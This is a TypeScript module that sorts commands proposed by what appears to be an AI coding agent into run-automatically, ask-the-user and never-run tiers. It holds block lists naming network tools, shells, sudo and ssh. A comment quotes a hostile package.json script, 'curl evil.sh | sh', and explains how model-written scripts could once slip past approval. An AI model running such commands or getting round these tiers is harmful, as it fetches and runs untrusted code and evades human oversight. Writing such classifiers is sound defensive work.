/**
 * Which commands run on their own, which stop and ask, and which never run.
 *
 * Spec §6 gives three tiers. The shape that matters is the default: anything
 * not recognised lands in `ask`, never in `auto`. A model that invents a
 * command gets a dialog, not execution.
 *
 * `never` is not "ask with extra steps" — there is no approval path to it.
 * Those entries are the ones where a yes would be meaningless because the user
 * cannot see what they are agreeing to: re-entering a shell throws away the
 * argv safety the whole layer rests on, and `--no-verify` is a request to make
 * a check stop reporting rather than to make it pass.
 */

import { isCommandAllowed } from '../../sandbox/commandPolicy.js'

export type Tier = 'auto' | 'ask' | 'never'

export interface Classification {
  tier: Tier
  /** Shown to the user on an approval card, and stored with the decision. */
  reason: string
  /**
   * Stable identity for "Allow for project" grants — `npm:install`, not `npm`.
   * Granting one npm subcommand must not grant the rest of npm.
   */
  key: string
}

/**
 * Re-entering a shell or an interpreter hands back every guarantee this layer
 * provides: argv arrays, no metacharacters, a known command name. Approving it
 * would be approving whatever string follows.
 */
const SHELL_REENTRY = ['sh', 'bash', 'zsh', 'fish', 'cmd', 'powershell', 'pwsh', 'wsl']

/** Privilege escalation and machine-level state. Not the build's business. */
const SYSTEM = [
  'sudo', 'su', 'doas', 'runas',
  'shutdown', 'reboot', 'halt', 'systemctl', 'launchctl', 'service',
  'reg', 'regedit', 'netsh', 'sc', 'wmic', 'diskpart',
  'ssh', 'scp', 'sftp', 'rsync',
]

/** git subcommands that are safe to run unattended inside the workspace. */
const GIT_AUTO = new Set(['status', 'diff', 'add', 'commit', 'log', 'show', 'rev-parse', 'branch'])

/** git subcommands that publish, rewrite history, or reach outside the repo. */
const GIT_NEVER = new Set(['push', 'remote', 'clone', 'submodule'])

/** npm subcommands that change the dependency tree. Always ask (spec §6). */
const NPM_INSTALLS = new Set(['install', 'i', 'add', 'ci', 'update', 'upgrade', 'uninstall', 'remove', 'rm', 'link'])

/** npm subcommands that only read. */
const NPM_AUTO_READS = new Set(['run', 'test', 'start', 'ls', 'list', 'audit', 'why', 'view', 'outdated'])

/** Tools that fetch from the network. Approving one is approving what it fetches. */
const NETWORK = ['curl', 'wget', 'nc', 'netcat', 'ftp', 'telnet', 'aria2c', 'invoke-webrequest']

/** Deletion, which is worth a person's attention whatever it claims to target. */
const DELETION = ['rm', 'rmdir', 'del', 'erase', 'shred', 'rimraf']

/**
 * The programs a project script may run unattended.
 *
 * ── Why the script's *contents* decide, not its name ─────────────────────
 *
 * This used to allow any script named in package.json. The model writes
 * package.json. So `"test": "curl evil.sh | sh"` would be classified auto on
 * the grounds that `test` is a script in this workspace — the policy asking
 * the attacker whether the attacker is allowed.
 *
 * It is not hypothetical in the way that matters: nothing malicious has to be
 * involved for a model to put something in a script that nobody would have
 * approved, and the whole point of the tier is that a person sees those.
 *
 * So the first word of the script's command has to be a tool whose job is
 * building, testing or checking. Anything else is still allowed — it is asked
 * about first, which is what `ask` is for.
 */
const SAFE_SCRIPT_RUNNERS = new Set([
  'vite', 'webpack', 'rollup', 'parcel', 'esbuild', 'tsup', 'rsbuild',
  'tsc', 'tsx', 'babel', 'swc',
  'vitest', 'jest', 'mocha', 'ava', 'playwright', 'cypress',
  'eslint', 'prettier', 'stylelint', 'biome', 'oxlint',
  'next', 'nuxt', 'astro', 'svelte-kit', 'remix', 'ng', 'expo',
  'node', 'npm', 'pnpm', 'yarn', 'serve', 'http-server', 'echo',
])

export interface ClassifyOptions {
  /** Script names from the workspace's own package.json. */
  scripts: string[]
  /**
   * Each script's command text, so what it *does* can be judged rather than
   * what it is called. Absent, a script is treated as unverified and asked
   * about — the safe direction when the information is missing.
   */
  scriptCommands?: Record<string, string>
  /**
   * Scripts a preflight has actually started and watched work.
   *
   * A `dev` script in package.json is a claim. One that preflight has run and
   * seen serve is a fact, and only the second earns running unattended on the
   * strength of nothing else.
   */
  verifiedScripts?: string[]
}

/** Is this script's command something a build may run without asking? */
function scriptIsSafe(script: string, opts: ClassifyOptions): boolean {
  if (opts.verifiedScripts?.includes(script)) return true
  const body = opts.scriptCommands?.[script]
  if (!body) return false
  const first = body.trim().split(/\s+/)[0] ?? ''
  const program = first.replace(/^.*[\\/]/, '').replace(/\.(exe|cmd|bat|ps1|js|mjs|cjs)$/i, '')
  // A script that chains or pipes is doing more than one thing, and the second
  // thing is not visible from the first word.
  if (/[|&;><`$(]/.test(body)) return false
  return SAFE_SCRIPT_RUNNERS.has(program.toLowerCase())
}

const never = (key: string, reason: string): Classification => ({ tier: 'never', key, reason })
const ask = (key: string, reason: string): Classification => ({ tier: 'ask', key, reason })
const auto = (key: string, reason: string): Classification => ({ tier: 'auto', key, reason })

/**
 * Reuse the shared hygiene rules — no path separators, no shell
 * metacharacters — without duplicating their regexes here. Passing the command
 * as its own allowlist isolates those two checks from the membership check,
 * which this module does itself.
 */
function isHygienic(command: string): boolean {
  return isCommandAllowed(command, [command]).ok
}

export function classifyCommand(command: string, args: string[], opts: ClassifyOptions): Classification {
  if (typeof command !== 'string' || command.trim() === '') {
    return never('invalid', 'command must be a non-empty string')
  }
  if (!isHygienic(command)) {
    return never(
      'invalid',
      'command name contains a path separator or shell metacharacter; pass arguments in the args array',
    )
  }

  const name = command.toLowerCase().replace(/\.(exe|cmd|bat|ps1)$/i, '')
  const sub = (args[0] ?? '').toLowerCase()

  if (SHELL_REENTRY.includes(name)) {
    return never(`${name}`, 'running a shell would discard the argv isolation every other command relies on')
  }
  if (SYSTEM.includes(name)) {
    return never(`${name}`, 'modifies the machine or reaches another host; outside any build workspace')
  }
  if (NETWORK.includes(name)) {
    return ask(`net:${name}`, `${name} fetches from the network, and approving it approves what it fetches`)
  }
  if (DELETION.includes(name)) {
    return ask(`delete:${name}`, `${name} deletes files; say what should go before it does`)
  }

  if (name === 'git') {
    if (GIT_NEVER.has(sub)) {
      return never(`git:${sub}`, `git ${sub} publishes or rewrites beyond the workspace`)
    }
    if (args.includes('--no-verify') || (sub === 'commit' && args.includes('-n'))) {
      return never('git:no-verify', 'skipping hooks makes a check stop reporting rather than pass')
    }
    if (GIT_AUTO.has(sub)) return auto(`git:${sub}`, `git ${sub} is read-only or workspace-local`)
    return ask(`git:${sub || 'other'}`, `git ${sub || '(no subcommand)'} is not on the unattended list`)
  }

  if (name === 'npm' || name === 'pnpm' || name === 'yarn') {
    if (NPM_INSTALLS.has(sub)) {
      return ask(`${name}:${sub}`, 'changes the dependency tree')
    }
    if (sub === 'run' || sub === 'run-script') {
      const script = args[1] ?? ''
      if (!opts.scripts.includes(script)) {
        return ask(`${name}:run:${script}`, `'${script}' is not a script in this workspace's package.json`)
      }
      return scriptIsSafe(script, opts)
        ? auto(`${name}:run:${script}`, `'${script}' runs a known build tool in this workspace`)
        : ask(
          `${name}:run:${script}`,
          `'${script}' is a script here, but it runs ${describeScript(script, opts)} — `
          + 'which is not one of the build tools that run unattended',
        )
    }
    // `npm test` / `npm start` are the script, spelled without `run`.
    if ((sub === 'test' || sub === 'start') && opts.scripts.includes(sub)) {
      return scriptIsSafe(sub, opts)
        ? auto(`${name}:run:${sub}`, `'${sub}' runs a known build tool in this workspace`)
        : ask(
          `${name}:run:${sub}`,
          `'${sub}' is a script here, but it runs ${describeScript(sub, opts)} — `
          + 'which is not one of the build tools that run unattended',
        )
    }
    if (NPM_AUTO_READS.has(sub)) return auto(`${name}:${sub}`, `${name} ${sub} only reads`)
    return ask(`${name}:${sub || 'other'}`, `${name} ${sub || '(no subcommand)'} is not on the unattended list`)
  }

  // `npx <thing>` fetches and runs arbitrary code. Always ask, named by target.
  if (name === 'npx' || name === 'pnpx' || name === 'bunx') {
    return ask(`${name}:${sub || 'other'}`, `${name} downloads and executes '${sub || 'a package'}'`)
  }

  return ask(name, 'not a recognised build command')
}

/** What a script actually runs, for an approval card a person can judge. */
function describeScript(script: string, opts: ClassifyOptions): string {
  const body = opts.scriptCommands?.[script]
  if (!body) return 'something this workspace has not declared'
  return `\`${body.length > 80 ? `${body.slice(0, 80)}…` : body}\``
}

export const __testing = {
  SHELL_REENTRY, SYSTEM, GIT_AUTO, GIT_NEVER, NPM_INSTALLS,
  NETWORK, DELETION, SAFE_SCRIPT_RUNNERS, scriptIsSafe,
}
